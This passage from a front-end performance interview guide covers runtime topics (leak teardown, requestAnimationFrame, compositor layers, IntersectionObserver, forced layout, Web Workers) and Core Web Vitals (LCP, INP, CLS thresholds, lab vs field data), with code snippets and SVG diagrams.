  <path d="M156.0,138.0L149.0,142.0L149.0,134.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="236.0,138.0 269.0,138.0"/>
  <path d="M276.0,138.0L269.0,142.0L269.0,134.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="332" y="104" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">1,000,000 entries</text>
  <text x="332" y="172" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">gone from the page</text>
  <text x="134" y="104" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">removeEventListener cuts here</text>
  <text x="134" y="172" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">clearInterval cuts here</text>
  <text x="200" y="211" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Cut both first arrows in unmount()</text>
  <text x="200" y="228" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">and nothing reaches the data any more.</text>
</svg>
```

Fix — return a teardown that reverses every subscription:

```javascript
function mountWidget(container) {
  const bigData = new Array(1_000_000).fill('x');
  const onResize = () => layout(bigData);
  const id = setInterval(() => refresh(container), 1000);
  window.addEventListener('resize', onResize);

  return function unmount() {
    window.removeEventListener('resize', onResize);  // release listener + bigData
    clearInterval(id);                               // release timer + container
  };
}
```

The rule: every `addEventListener`, `setInterval`, observer, or subscription needs a matching teardown tied to the element/component lifecycle.

### Q10. Where should you do visual updates — `setTimeout`, `setInterval`, or `requestAnimationFrame`? Why?

Use **`requestAnimationFrame`** for anything visual. rAF callbacks run **once per frame, just before the browser paints**, so your updates are synced to the display's refresh rate and coalesced with the browser's own rendering.

`setTimeout`/`setInterval` fire on the timer queue at an arbitrary point relative to the frame, so you can update the DOM two or three times between paints (wasted work) or miss the frame entirely (jank). They also keep firing in a **background tab**, whereas rAF pauses when the tab is hidden — saving CPU and battery.

```javascript
// Smooth animation loop, synced to paint, auto-pauses in background tabs
function loop(timestamp) {
  update(timestamp);         // move things
  render();                  // write to the DOM
  requestAnimationFrame(loop);
}
requestAnimationFrame(loop);
```

rAF is also the right place to **batch DOM writes** you computed elsewhere, so they land in the paint phase rather than forcing a mid-frame reflow. For non-visual periodic work (polling an API), a timer is fine — rAF is specifically for things the user sees.

### Q11. How does the browser decide to put something on its own compositor layer, and why does that matter?

The browser promotes an element to its own **compositor layer** (a separately-painted texture the GPU can move independently) when it detects it will be animated or needs isolation — e.g. `will-change: transform`, an active `transform`/`opacity` transition, `position: fixed`, video, canvas, or 3D transforms (`translateZ(0)`).

Why it matters: once an element is on its own layer, animating its `transform`/`opacity` is **composite-only** — the main thread doesn't repaint anything, the compositor just re-positions the existing texture on the GPU. That's how you get buttery 60fps animations that keep running even while the main thread is busy.

The catch is **layer explosion**: each layer consumes GPU memory, and too many layers (or huge ones) cost more to manage than they save — you can make things *slower*. So:

- Add `will-change: transform` right before an animation and remove it after; don't leave it on hundreds of elements.
- Check the DevTools **Layers** panel to see what got promoted and how much memory it uses.
- Promote the thing you're actually animating, not its container.

### Q12. Your React (or any framework) app re-renders too much and feels sluggish. How do you diagnose and fix it?

First **measure, don't guess**. Record a Performance profile while reproducing the slowness and look for long tasks and repeated component work; use the framework's profiler (React DevTools Profiler flame graph) to see which components render and *why*.

Common causes and fixes (framework-agnostic ideas, React names as examples):

- **New object/array/function identities each render** passed as props → children re-render. Fix: stabilize references (`useMemo`/`useCallback`, or hoist constants out).
- **State too high in the tree** → a change re-renders a huge subtree. Fix: colocate state lower, or split contexts so unrelated consumers don't re-render.
- **Expensive derived computation on every render**. Fix: memoize the computation, or precompute.
- **Rendering huge lists**. Fix: virtualization (Q7), not memoization.

```javascript
// Unstable prop identity — child re-renders every parent render
<List onSelect={(id) => open(id)} items={items.filter(Boolean)} />

// Stable — memoized handler + memoized derived data
const onSelect = useCallback((id) => open(id), []);
const visible = useMemo(() => items.filter(Boolean), [items]);
<List onSelect={onSelect} items={visible} />
```

But memoization isn't free (comparison + memory), so apply it where the profiler shows real cost, not everywhere. If the re-renders are cheap, leave them — premature memoization adds complexity for no gain.

### Q13. Explain how `IntersectionObserver` helps runtime performance versus listening to scroll.

A naive "is this element visible?" implementation listens to `scroll` and calls `getBoundingClientRect()` on each candidate — every scroll event, on the main thread, forcing layout reads in the hottest path there is. That's a recipe for jank.

**`IntersectionObserver`** flips it: you register elements and the browser tells you *asynchronously, off the main thread*, when their intersection with the viewport (or a root) crosses a threshold. No per-frame scroll handler, no forced layout, no thrashing.

```javascript
const io = new IntersectionObserver((entries) => {
  for (const e of entries) {
    if (e.isIntersecting) {
      loadImage(e.target);     // lazy-load, fire analytics, start animation...
      io.unobserve(e.target);  // stop watching once handled
    }
  }
}, { rootMargin: '200px' });   // start 200px early

document.querySelectorAll('img[data-src]').forEach(img => io.observe(img));
```

Use it for lazy-loading images/components, infinite scroll (observe a sentinel at the bottom), triggering enter animations, and impression tracking. Remember to `disconnect()` or `unobserve()` when done, or the observer is another leak (Q8).

### Q14. What is a forced synchronous layout (layout trashing's root cause) and how do you avoid it?

The browser normally **batches** style/DOM changes and computes layout once, lazily, before the next paint. A **forced synchronous layout** happens when you *read* a layout-dependent property (`offsetTop`, `offsetHeight`, `getBoundingClientRect`, `scrollHeight`, `getComputedStyle`) *after* having written to the DOM in the same task — the browser must flush pending changes and reflow *right now* to give you a correct answer.

Do that in a loop and you get one forced reflow per iteration (layout thrashing, Q2).

```javascript
// Forces layout on every iteration: write invalidates, next read must reflow
els.forEach(el => {
  el.classList.add('big');            // WRITE (invalidates layout)
  console.log(el.getBoundingClientRect().height); // READ (forces sync reflow)
});
```

Avoid it by **separating the read and write phases**: read all the values you need first (while layout is clean), then apply all the writes. Cache layout values instead of re-reading them in a loop. For visual work, schedule writes in `requestAnimationFrame`. DevTools flags these as "Forced reflow is a likely performance bottleneck" with a purple marker in the Performance timeline.

### Q15. When would you reach for a Web Worker, and what can't it do?

Reach for a **Web Worker** when you have **CPU-heavy work that would block the main thread** and doesn't need the DOM: parsing/processing large JSON or CSV, image manipulation, encryption/hashing, compression, running a WASM module, diffing big datasets, syntax highlighting. The worker runs on its **own thread**, so the main thread stays free to handle input and paint — no jank.

```javascript
// main thread
const worker = new Worker('parse-worker.js');
worker.postMessage(bigPayload);
worker.onmessage = (e) => render(e.data);   // result comes back async

// parse-worker.js
onmessage = (e) => {
  const result = expensiveParse(e.data);     // runs off the main thread
  postMessage(result);
};
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 272" role="img" aria-label="Parsing on the main thread blocks input, in a worker the main thread stays free and gets the result by message" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Move the parse off the main thread</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">On the main thread</text>
  <rect x="14" y="52" width="260" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="144.0" y="71.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">expensive parse</text>
  <rect x="278" y="52" width="108" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="332.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">render</text>
  <text x="144" y="98" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">input and paint wait</text>
  <text x="14" y="132" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">With a worker</text>
  <text x="14" y="161" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">main</text>
  <rect x="62" y="142" width="220" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="172.0" y="161.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">free for input and paint</text>
  <rect x="304" y="142" width="82" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="345.0" y="161.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">render</text>
  <text x="14" y="219" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">worker</text>
  <rect x="84" y="200" width="198" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="183.0" y="219.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">expensive parse</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="72.0,172.0 72.0,215.0 77.0,215.0"/>
  <path d="M84.0,215.0L77.0,219.0L77.0,211.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="282.0,215.0 316.0,215.0 316.0,179.0"/>
  <path d="M316.0,172.0L320.0,179.0L312.0,179.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="80" y="190" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">postMessage</text>
  <text x="308" y="190" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">result</text>
  <text x="200" y="264" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A worker has no DOM: it computes, the page draws.</text>
</svg>
```

Constraints: a worker has **no DOM access**, no `window`/`document`, and communicates only by **message passing** (structured-clone copies data, unless you use Transferable objects like `ArrayBuffer` to hand off ownership without copying). It can't directly touch React state or the UI — it computes and returns data, and the main thread renders it. Distinguish from a **Service Worker**, which is a network proxy for caching/offline, not a place to run app compute.

### Q16. A page is smooth on your MacBook but janky on a mid-range phone. Why, and how do you approach it?

Because your machine hides the cost. A phone has a **slower CPU** (long tasks that take 20ms on your laptop take 100ms there), **less memory** (leaks and large heaps bite sooner, GC pauses are longer), a **weaker GPU** (layer/composite budget is smaller), and often a **slower network** — and it may be thermally throttling. The 16.6ms frame budget is the same, but the work that fits into it is far less.

Approach it methodically:

- **Reproduce the constraints locally**: DevTools → Performance → enable **4x/6x CPU throttling** and network throttling. Profile on the throttled profile, not your native one.
- **Test on a real low-end device** if you can — emulation misses GPU and thermal effects.
- **Find the long tasks and forced reflows** in the throttled trace; those are amplified most on weak CPUs.
- **Cut main-thread work**: virtualize long lists, break up long tasks, move compute to a Worker, prefer composite-only animations.
- **Watch memory**: on constrained devices, detached-DOM and cache leaks cause crashes, not just slowness.
- **Verify with field data (RUM)**, not just your lab run — real users' devices are the ground truth (see the Measurement topic).

The mental shift: your dev machine is the best case your users will ever have; design for the p75 device, not yours.

## Core Web Vitals & Measurement

### Summary

**What this topic covers**

You can't optimize what you don't measure — and you'll waste days optimizing the wrong thing if you measure it badly. This topic is about **quantifying front-end performance**: the metrics that matter, how to collect them, and how to read them before touching code. Two concern areas: (1) the **user-centric metrics** — Google's **Core Web Vitals** (**LCP** for loading, **INP** for interactivity, **CLS** for visual stability) plus the supporting cast (**TTFB**, **FCP**, TTI) — what each captures, its "good" threshold, what commonly hurts it, and the fix; and (2) the **tooling and methodology** — **lab (synthetic) vs field (RUM)** data and why they disagree, the browser **Performance APIs** (`performance.now`, `PerformanceObserver`, Navigation/Resource Timing, the `web-vitals` library), the DevTools Performance panel, and the discipline of measuring first. The 15 questions here train you to walk into "the site feels slow" with a plan instead of a guess. Runtime jank (long tasks, layout thrashing) lives in the Runtime topic; this one is about *seeing* it.

**Mental model**

Think of performance measurement as answering three questions in order: **What is the user actually experiencing? Where in the timeline does it go wrong? What is the single biggest cost?** Core Web Vitals map to what the user *feels*: LCP = "did the main content show up?", INP = "did the page respond when I tapped?", CLS = "did things jump around while I was reading?". These are deliberately user-perceived, not machine-internal — a 200ms server response means nothing if the largest image takes 4s. The second mental split is **lab vs field**. Lab data (Lighthouse, DevTools) is a controlled single run on your machine — great for debugging and reproducibility, but it's *one* device on *one* network. Field data (RUM, the Chrome UX Report) is what real users on real devices actually got, aggregated at the **75th percentile** — the ground truth, but noisy and slow to move. You debug in the lab and you *judge success* in the field. The third principle: **measure before and after every change**, because intuition about front-end cost is routinely wrong.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 288" role="img" aria-label="Three phone sketches: LCP when the largest element paints, INP from a tap to the next paint, CLS when content jumps" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">What each vital feels like</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="69" y="52" text-anchor="middle">LCP</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="18" y="62" width="102" height="138" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="69" y="220" text-anchor="middle">Main thing shown?</text>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="69" y="236" text-anchor="middle">2.5 s or less</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="52" text-anchor="middle">INP</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="149" y="62" width="102" height="138" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="220" text-anchor="middle">Did it respond?</text>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="200" y="236" text-anchor="middle">200 ms or less</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="331" y="52" text-anchor="middle">CLS</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="280" y="62" width="102" height="138" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="331" y="220" text-anchor="middle">Did it jump?</text>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="331" y="236" text-anchor="middle">0.1 or less</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="26" y="70" width="86" height="10" rx="2"/>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="26" y="86" width="86" height="62" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="69" y="114" text-anchor="middle">largest</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="69" y="129" text-anchor="middle">element</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="26" y="156" width="86" height="6" rx="2"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="26" y="168" width="86" height="6" rx="2"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="26" y="180" width="50" height="6" rx="2"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="157" y="74" width="86" height="6" rx="2"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="157" y="86" width="86" height="6" rx="2"/>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="165" y="104" width="70" height="28" rx="6"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="122" text-anchor="middle">tap</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="200,134 200,158"/>
  <path fill="var(--accent)" d="M200,166L195.5,158L204.5,158Z"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="157" y="168" width="86" height="22" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="183" text-anchor="middle">next paint</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="288" y="70" width="86" height="34" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="331" y="91" text-anchor="middle">late ad</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="288" y="112" width="86" height="14" rx="2"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="331,120 331,150"/>
  <path fill="var(--accent)" d="M331,158L326.5,150L335.5,150Z"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="288" y="160" width="86" height="14" rx="2"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="331" y="190" text-anchor="middle">pushed down</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="262" text-anchor="middle">Judge success on real visits: a page passes when</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="277" text-anchor="middle">75% of them meet the threshold. Debug in the lab.</text>
</svg>
```

**Key terms**

- **LCP (Largest Contentful Paint)** — time until the largest content element (image, video, text block) is painted. Good: **≤2.5s**. Loading metric.
- **INP (Interaction to Next Paint)** — worst-case (near-worst) latency from a user interaction to the next paint, across the whole visit. Good: **≤200ms**. Replaced **FID** in March 2024. Interactivity metric.
- **CLS (Cumulative Layout Shift)** — sum of unexpected layout shift scores. Good: **≤0.1**. Visual-stability metric.
- **TTFB (Time to First Byte)** — time from navigation to the first response byte; server + network. Feeds LCP.
- **FCP (First Contentful Paint)** — first time *any* content paints. Good: ≤1.8s.
- **TTI (Time to Interactive)** — when the page is reliably responsive; a lab-only, somewhat deprecated metric.
- **Lab / synthetic data** — a controlled single run (Lighthouse, DevTools) in a simulated environment.
- **Field / RUM data** — Real User Monitoring; metrics from actual visitors, reported at the **p75**.
- **CrUX (Chrome UX Report)** — Google's public field dataset powering "Core Web Vitals assessment: passed".
- **PerformanceObserver** — API to subscribe to performance entries (LCP, layout shifts, long tasks, resource timing) as they happen.
- **`web-vitals`** — the small Google library that measures CWV in the field the same way Chrome does.
- **p75** — the 75th percentile; CWV "passes" when 75% of visits meet the threshold.

**Why interviewers ask this**

Because "make it faster" is a senior skill only if you can say *what* faster means and *prove* it. Juniors optimize by vibes — they add lazy loading everywhere and hope. Seniors say "LCP is 4.1s at p75, the LCP element is the hero image, it's not preloaded and TTFB is 900ms — so I'll fix the server response and preload the image, then re-measure in the field." The interviewer is checking three things: do you know the *current* metrics (LCP/INP/CLS and their thresholds, and that INP replaced FID)? Do you understand *why lab and field disagree* (a real senior trap — a green Lighthouse score with failing field data)? And do you have a *methodology* — measure, find the biggest cost, fix that one thing, re-measure — rather than a grab-bag of tips? Being fluent with the Performance APIs and the DevTools panel shows you actually do this, not just read about it.

**Common confusions**

- "FID is still a Core Web Vital" — no, **INP replaced FID** in March 2024. FID only measured the *first* input's delay; INP measures responsiveness across the whole visit.
- "A green Lighthouse score means my users are fine" — Lighthouse is *lab* data on a simulated fast device. Real users on slow phones can still be failing CWV in the field.
- "CLS measures all layout shifts" — only *unexpected* ones; shifts within 500ms of a user interaction are excluded (you asked for them).
- "LCP is when the page finishes loading" — it's when the *largest visible element* paints, which is usually well before full load.
- "TTFB and FCP are the same" — TTFB is the first *byte*; FCP is the first *pixel* of content, which comes later.
- "INP is measured per interaction" — it's reported as (near) the *worst* interaction across the visit, so one slow handler tanks it.

**What follows from this topic**

Measurement is the compass for every other performance topic. LCP points back at the **loading** work (critical path, resource hints, image optimization); INP points straight at the **Runtime** topic (long tasks, the event loop, breaking up work); CLS points at layout stability (reserving space, dimensions on images/ads). The lab-vs-field distinction reappears whenever you deploy: your CI Lighthouse run is lab, your dashboards are field. Once you can measure, the **Rendering Strategies** topic becomes a measurable tradeoff — CSR vs SSR isn't a religious argument, it's an LCP/TTFB/INP curve you can compare with data.

### Q1. What are the three Core Web Vitals, their thresholds, and what each measures?

Three metrics, each covering a different dimension of user experience, each with a "good" threshold measured at the **75th percentile** of real visits:

| Vital | Measures | Good | Needs work | Poor |
|---|---|---|---|---|
| **LCP** — Largest Contentful Paint | **Loading** — when the largest content element paints | ≤ 2.5s | ≤ 4s | > 4s |
| **INP** — Interaction to Next Paint | **Interactivity** — responsiveness to user input across the visit | ≤ 200ms | ≤ 500ms | > 500ms |
| **CLS** — Cumulative Layout Shift | **Visual stability** — how much content unexpectedly moves | ≤ 0.1 | ≤ 0.25 | > 0.25 |

- **LCP** answers "did the main thing show up fast?" — usually the hero image or headline.
- **INP** answers "when I tapped/typed, did the page respond?" — it superseded FID in March 2024 and captures the (near-)worst interaction latency of the whole session, not just the first.
- **CLS** answers "did stuff jump around while I was reading/tapping?" — it's unitless (a score, not time).

A page "passes Core Web Vitals" only when it meets all three thresholds at p75 in field data. These three are what Google uses for the search-ranking signal, which is why they get outsized attention.

### Q2. INP replaced FID — what's the difference and why did they change it?

**FID (First Input Delay)** only measured the delay before the browser *started* processing the **first** interaction — and only the input delay, not the handler work or the render. It was easy to pass (most first inputs happen early, before the main thread is busy) and didn't reflect the many interactions later in a session.

**INP (Interaction to Next Paint)** measures the **full** latency of interactions — input delay + event handler processing + the next paint — for *all* interactions across the visit, and reports the worst (technically near-worst, excluding a few outliers on high-interaction pages).

```text
FID:  [ input delay ] | handler runs...            (only measures this gap, first input only)
INP:  [ input delay ][ handler processing ][ presentation delay ]   (whole thing, every interaction)
       tap ......................................... next paint
```

They changed it because FID gave a falsely rosy picture — sites passed FID while feeling unresponsive on later interactions (a slow dropdown, a laggy filter). INP correlates far better with perceived responsiveness. The practical consequence: INP sends you straight to the **Runtime** topic — long tasks, heavy event handlers, and main-thread blocking are what hurt it, and breaking up work / yielding to the main thread is the fix.

### Q3. What is CLS, how is it scored, and how do you fix a high CLS?

**CLS** is the score of the worst burst (session window) of **unexpected layout shifts** — content that moves *after* it was already painted, without a user action causing it. Each shift's score = **impact fraction** (how much of the viewport moved) × **distance fraction** (how far it moved). Shifts within 500ms of a user interaction are excluded (you clicked "expand", so that shift is expected). Good is **≤ 0.1**.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 274" role="img" aria-label="A late banner pushes the text down, and the shift score is impact fraction times distance fraction" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Scoring one layout shift</text>
  <text x="90" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Painted</text>
  <rect x="30" y="48" width="120" height="150" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="250" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Late banner arrives</text>
  <rect x="190" y="48" width="120" height="150" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="38" y="56" width="104" height="56" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="90.0" y="88.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">text</text>
  <rect x="198" y="56" width="104" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="250.0" y="77.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">banner</text>
  <rect x="198" y="94" width="104" height="56" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="250.0" y="126.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">text</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="318.0,56.0 318.0,87.0"/>
  <path d="M318.0,94.0L314.0,87.0L322.0,87.0Z" fill="var(--accent)"/>
  <text x="326" y="72" text-anchor="start" font-size="11.5" fill="var(--accent)">how far</text>
  <text x="326" y="87" text-anchor="start" font-size="11.5" fill="var(--accent)">it moved</text>
  <text x="200" y="220" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">score = impact fraction x distance fraction</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">impact: how much of the viewport moved</text>
  <text x="200" y="266" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Reserve the banner's space and the score is zero.</text>
</svg>
```

Classic causes and fixes:

- **Images/video without dimensions** — reserve space with `width`/`height` attributes or CSS `aspect-ratio` so the browser lays out the box before the asset loads.
- **Ads/embeds/iframes** that inject after load — reserve a fixed-size container.
- **Web fonts** causing FOUT/reflow (text reflows when the custom font swaps) — use `font-display: optional`/`swap` thoughtfully and preload the font.
- **Dynamically injected content** (banners, "cookie" bars) pushing content down — reserve space or overlay instead of insert.
- **Actions that shift content** — animate with `transform`, not by changing layout properties.

```html
<!-- Bad: no dimensions → content below jumps when the image loads -->
<img src="/hero.jpg" alt="hero" />

<!-- Good: box is reserved before load, no shift -->
<img src="/hero.jpg" alt="hero" width="1200" height="600" />
```

The mental rule: **reserve space for anything that arrives late.**

### Q4. What's the difference between lab and field data, and why do they disagree?

**Lab (synthetic) data** is a controlled single run in a simulated environment — Lighthouse, DevTools, a CI performance test. Same device, same network, repeatable. Great for *debugging* and catching regressions before deploy.

**Field (RUM) data** is Real User Monitoring — metrics collected from *actual visitors* on their own devices and networks, aggregated (usually at p75). Google's **CrUX** report is the canonical public field dataset and the source of the "passed/failed" assessment in Search Console. This is *ground truth* for user experience.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 258" role="img" aria-label="An illustrative right-skewed spread of real load times with the 75th percentile marked, and a single faster lab run" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">One lab run, many real visits</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="30.0,54.0 30.0,190.0 386.0,190.0"/>
  <text x="386" y="206" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">slower</text>
  <text x="30" y="48" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">real visits</text>
  <path fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" d="M37.4,190.0C38.3,189.9 41.0,190.2 42.9,189.7C44.7,189.2 46.6,188.8 48.4,187.1C50.2,185.4 52.1,182.9 53.9,179.4C55.8,175.8 57.6,171.0 59.4,165.7C61.3,160.5 63.1,154.1 65.0,147.9C66.8,141.7 68.6,134.8 70.5,128.5C72.3,122.3 74.2,115.9 76.0,110.3C77.8,104.8 79.7,99.5 81.5,95.1C83.4,90.6 85.2,86.8 87.0,83.7C88.9,80.5 90.7,78.1 92.6,76.3C94.4,74.4 96.2,73.3 98.1,72.6C99.9,71.9 101.8,71.9 103.6,72.2C105.4,72.5 107.3,73.3 109.1,74.3C111.0,75.3 112.8,76.8 114.6,78.4C116.5,80.0 118.3,81.9 120.2,83.8C122.0,85.8 123.8,88.0 125.7,90.2C127.5,92.4 129.4,94.7 131.2,97.0C133.0,99.4 134.9,101.7 136.7,104.1C138.6,106.4 140.4,108.8 142.2,111.1C144.1,113.4 145.9,115.7 147.8,118.0C149.6,120.2 151.4,122.4 153.3,124.5C155.1,126.6 157.0,128.7 158.8,130.7C160.6,132.7 162.5,134.6 164.3,136.4C166.2,138.3 168.0,140.1 169.8,141.8C171.7,143.5 173.5,145.1 175.4,146.6C177.2,148.2 179.0,149.7 180.9,151.1C182.7,152.5 184.6,153.8 186.4,155.1C188.2,156.4 190.1,157.6 191.9,158.8C193.8,159.9 195.6,161.0 197.4,162.1C199.3,163.1 201.1,164.1 203.0,165.0C204.8,166.0 206.6,166.9 208.5,167.7C210.3,168.5 212.2,169.3 214.0,170.1C215.8,170.8 217.7,171.5 219.5,172.2C221.4,172.9 223.2,173.5 225.0,174.1C226.9,174.7 228.7,175.3 230.6,175.8C232.4,176.4 234.2,176.9 236.1,177.3C237.9,177.8 239.8,178.3 241.6,178.7C243.4,179.1 245.3,179.5 247.1,179.9C249.0,180.3 250.8,180.6 252.6,181.0C254.5,181.3 256.3,181.6 258.2,181.9C260.0,182.2 261.8,182.5 263.7,182.8C265.5,183.1 267.4,183.3 269.2,183.5C271.0,183.8 272.9,184.0 274.7,184.2C276.6,184.4 278.4,184.6 280.2,184.8C282.1,185.0 283.9,185.2 285.8,185.4C287.6,185.5 289.4,185.7 291.3,185.9C293.1,186.0 295.0,186.1 296.8,186.3C298.6,186.4 300.5,186.5 302.3,186.7C304.2,186.8 306.0,186.9 307.8,187.0C309.7,187.1 311.5,187.2 313.4,187.3C315.2,187.4 317.0,187.5 318.9,187.6C320.7,187.7 322.6,187.7 324.4,187.8C326.2,187.9 328.1,188.0 329.9,188.0C331.8,188.1 333.6,188.2 335.4,188.2C337.3,188.3 339.1,188.4 341.0,188.4C342.8,188.5 344.6,188.5 346.5,188.6C348.3,188.6 350.2,188.7 352.0,188.7C353.8,188.8 355.7,188.8 357.5,188.8C359.4,188.9 361.2,188.9 363.0,188.9C364.9,189.0 366.7,189.0 368.6,189.1C370.4,189.1 373.2,189.1 374.1,189.1"/>
  <rect x="158.9" y="130.8" width="4" height="59.2" fill="currentColor" fill-opacity="0.3"/>
  <rect x="164.9" y="137.0" width="4" height="53.0" fill="currentColor" fill-opacity="0.3"/>
  <rect x="170.9" y="142.7" width="4" height="47.3" fill="currentColor" fill-opacity="0.3"/>
  <rect x="176.9" y="147.9" width="4" height="42.1" fill="currentColor" fill-opacity="0.3"/>
